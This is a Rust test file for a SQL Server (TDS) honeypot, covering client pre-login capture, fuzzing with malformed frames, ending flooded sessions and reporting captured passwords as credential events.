#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn sql_client_when_available() {
    let Some((name, path)) = find_sql_client() else {
        eprintln!("skipping: no sqlcmd or tsql on the PATH");
        return;
    };
    let mut farm = tds_farm(ALPHA_SERVICE).await;
    let port = farm.addr(DECOY_IP, TDS_PORT).port();
    let mut cmd = tokio::process::Command::new(&path);
    if name == "sqlcmd" {
        cmd.args([
            "-S",
            &format!("tcp:127.0.0.1,{port}"),
            "-U",
            SA.0,
            "-P",
            SA.1,
            "-C",
            "-Q",
            "select @@version",
        ]);
    } else {
        cmd.args([
            "-H",
            "127.0.0.1",
            "-p",
            &port.to_string(),
            "-U",
            SA.0,
            "-P",
            SA.1,
        ]);
    }
    cmd.stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .kill_on_drop(true);
    let mut child = cmd.spawn().unwrap_or_else(|e| panic!("{name}: {e}"));
    if let Some(mut stdin) = child.stdin.take() {
        let _ = stdin.write_all(b"select @@version\ngo\nquit\n").await;
    }
    let out = tokio::time::timeout(Duration::from_secs(60), child.wait_with_output()).await;
    eprintln!("{name}: {out:?}");
    // Whatever the client makes of the illustrative persona, its pre-login is captured.
    let events = farm
        .wait_for("pre-login", |v| !db_commands(v, "PreLogin").is_empty())
        .await;
    assert!(!db_commands(&events, "PreLogin").is_empty());
    farm.stop().await;
}

fn input() -> impl Strategy<Value = Vec<u8>> {
    let prelogin = frame(
        ptype::PRELOGIN,
        0,
        &prelogin_payload(encrypt::NOT_SUP),
        4096,
        0,
        1,
    )
    .0;
    let login = frame(ptype::LOGIN7, 0, &login_as(SA.0, SA.1).encode(), 4096, 0, 2).0;
    let both = [prelogin.clone(), login].concat();
    prop_oneof![
        proptest::collection::vec(any::<u8>(), 0..2048),
        proptest::collection::vec(any::<u8>(), 0..1024).prop_map(move |tail| [
            prelogin.clone(),
            tail
        ]
        .concat()),
        proptest::collection::vec(any::<u8>(), 0..1024)
            .prop_map(move |tail| [both.clone(), tail].concat()),
        proptest::collection::vec(any::<u8>(), 0..512).prop_map(|tail| [
            vec![0x12, 0x00, 0xFF, 0xFF, 0, 0, 1, 0],
            tail
        ]
        .concat()),
    ]
}

#[test]
fn arbitrary_bytes_never_panic_and_every_session_ends() {
    let rt = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(4)
        .enable_all()
        .build()
        .unwrap_or_else(|e| panic!("{e}"));
    let front = Arc::new(ChannelFrontend::new(64));
    let mut farm = rt.block_on(channel_farm(front.clone()));
    let counter = AtomicU32::new(1);
    let mut runner = TestRunner::new(Config {
        cases: 48,
        failure_persistence: None,
        ..Config::default()
    });
    let result = runner.run(&input(), |bytes| {
        let n = counter.fetch_add(1, Ordering::SeqCst);
        let peer = SocketAddr::new(
            IpAddr::V4(Ipv4Addr::from(0x0a31_0000 + n)),
            u16::try_from(20_000 + n % 40_000).unwrap_or(20_000),
        );
        rt.block_on(async {
            let mut io = front
                .connect(peer, tds_ep(), 64 * 1024)
                .await
                .ok_or_else(|| TestCaseError::fail("endpoint not served"))?;
            let _ = io.write_all(&bytes).await;
            let _ = io.shutdown().await;
            let ended = tokio::time::timeout(Duration::from_secs(20), async {
                let mut buf = [0u8; 4096];
                loop {
                    match io.read(&mut buf).await {
                        Ok(0) | Err(_) => break,
                        Ok(_) => {}
                    }
                }
            })
            .await;
            prop_assert!(ended.is_ok(), "session did not end for {:?}", bytes);
            let ip = peer.ip().to_string();
            let mut found = false;
            for _ in 0..400 {
                let v = farm.event_values();
                if summaries(&v)
                    .iter()
                    .any(|e| str_at(e, "/source/ip") == Some(ip.as_str()))
                {
                    found = true;
                    break;
                }
                tokio::time::sleep(Duration::from_millis(25)).await;
            }
            prop_assert!(found, "no summary for {peer} after {:?}", bytes);
            Ok(())
        })
    });
    if let Err(e) = result {
        panic!("{e}");
    }

    // A message that never ends, far over the persona's message bound, ends the session.
    rt.block_on(async {
        let p = SocketAddr::new(IpAddr::V4(Ipv4Addr::new(10, 41, 0, 1)), 30_000);
        let io = front
            .connect(p, tds_ep(), 64 * 1024)
            .await
            .unwrap_or_else(|| panic!("not served"));
        let mut c = Client::new(io);
        assert!(logged(&c.logged_in(SA.0, SA.1).await));
        let chunk = {
            let body = encode_sql_batch(Some(&[]), &"A".repeat(2000));
            let (mut pkt, _) = frame(ptype::SQL_BATCH, 0, &body, 8192, 0, 1);
            // Clear the end-of-message bit: the message goes on and on.
            if let Some(status) = pkt.get_mut(1) {
                *status = 0;
            }
            pkt
        };
        let wrote = tokio::time::timeout(Duration::from_secs(30), async {
            let mut total = 0usize;
            while total < 8 * 1024 * 1024 {
                if c.io.write_all(&chunk).await.is_err() {
                    break;
                }
                total += chunk.len();
            }
            total
        })
        .await;
        assert!(wrote.is_ok(), "the decoy stopped reading without closing");
        assert!(
            c.closed_within(Duration::from_secs(20)).await,
            "flooded session did not end"
        );
        farm.stop().await;
    });
}

/// A connection string with more passwords than the engine reads in one string: the farm
/// reads the statement in pieces, so each of them has its credential event and is cut.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn passwords_past_the_readers_limit_of_one_string_are_reported_and_cut() {
    let mut farm = tds_farm(ALPHA_SERVICE).await;
    let mut c = connect(&farm).await;
    assert!(logged(&c.logged_in(SA.0, SA.1).await));
    let keys: Vec<String> = (0..80).map(|i| format!("pwd=Qz{i:02}")).collect();
    let _ = c.batch(&format!("SELECT '{}'", keys.join(";"))).await;
    drop(c);
    let _ = farm.wait_summaries(1).await;
    let events = farm
        .wait_for("the batch", |v| db_commands(v, "SQLBatch").len() == 1)
        .await;
    assert_events_valid(&events);
    let reported: Vec<String> = of_dataset(&events, "rshoney.credential")
        .into_iter()
        .filter(|e| str_at(e, "/rshoney/credential/mechanism") == Some("tds_statement"))
        .map(|e| e.to_string())
        .collect();
    assert_eq!(reported.len(), 80);
    for i in 0..80 {
        let password = format!("Qz{i:02}");
        assert_eq!(
            reported.iter().filter(|e| e.contains(&password)).count(),
            1,
            "{password}"
        );
        for e in &events {
            if e["event"]["dataset"] != "rshoney.credential" {
                assert!(!e.to_string().contains(&password), "{password}: {e}");
            }
        }
    }
    farm.stop().await;
}
